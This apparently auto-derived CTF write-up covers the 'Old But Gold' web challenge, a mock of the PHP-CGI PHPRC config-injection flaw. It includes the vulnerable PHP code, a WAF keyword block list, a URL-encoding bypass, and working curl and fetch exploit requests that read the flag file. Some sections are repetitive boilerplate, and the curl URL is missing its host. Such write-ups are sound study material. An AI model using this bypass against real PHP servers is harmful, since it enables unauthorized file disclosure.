# Old But Gold

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-90130F7DF0A44FCD`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/old-but-gold/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/old-but-gold/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Our company just deployed a legacy 2012 internal logistics portal. The developers swear it's completely safe. Can you prove them wrong? Files: src/

## Concept

The app has a hidden "legacy" endpoint triggered via the PHPRC query parameter: This mimics the real CVE where PHPRC=/dev/fd/0 allows injecting PHP config via POST body.

## Objective

Reproduce the documented solution for Old But Gold and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability — PHP-CGI `PHPRC` legacy mode
- WAF Bypass
- Exploit
- Exploit (command 2)

## Tools

curl, file

## Phases

### analysis: Vulnerability — PHP-CGI `PHPRC` legacy mode

The app has a hidden "legacy" endpoint triggered via the PHPRC query parameter: This mimics the real CVE where PHPRC=/dev/fd/0 allows injecting PHP config via POST body.

```php
if (isset($_GET['PHPRC']) && $_GET['PHPRC'] === '/dev/fd/0') {
    parse_str(file_get_contents('php://input'), $legacy_configs);
    if (isset($legacy_configs['auto_prepend_file'])) {
        readfile($legacy_configs['auto_prepend_file']);
    }
}
```

### exploitation: WAF Bypass

A simple WAF blocks keywords including auto_prepend_file: The WAF checks the raw request body string. But parse_str() URL-decodes keys before processing them. URL-encode the first character to bypass: auto_prepend_file → %61uto_prepend_file

```php
$waf_blocked = ['allow_url_include', 'auto_prepend_file', 'php://', 'data://'];
```

### exploitation: Exploit

Response includes: Browser console version:

```bash
curl -X POST "http:///index.php?PHPRC=/dev/fd/0" \
     -d "%61uto_prepend_file=internal/flag"
```

### exploitation: Exploit (command 2)

Response includes: Browser console version:

Documented artifact:

<REDACTED_FLAG>

### exploitation: Exploit (command 3)

Response includes: Browser console version:

```javascript
fetch('/index.php?PHPRC=/dev/fd/0', {
    method: 'POST',
    body: '%61uto_prepend_file=internal/flag',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'}
}).then(r => r.text()).then(d => document.body.innerHTML = '' + d + '');
```

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/old-but-gold/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/old-but-gold/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
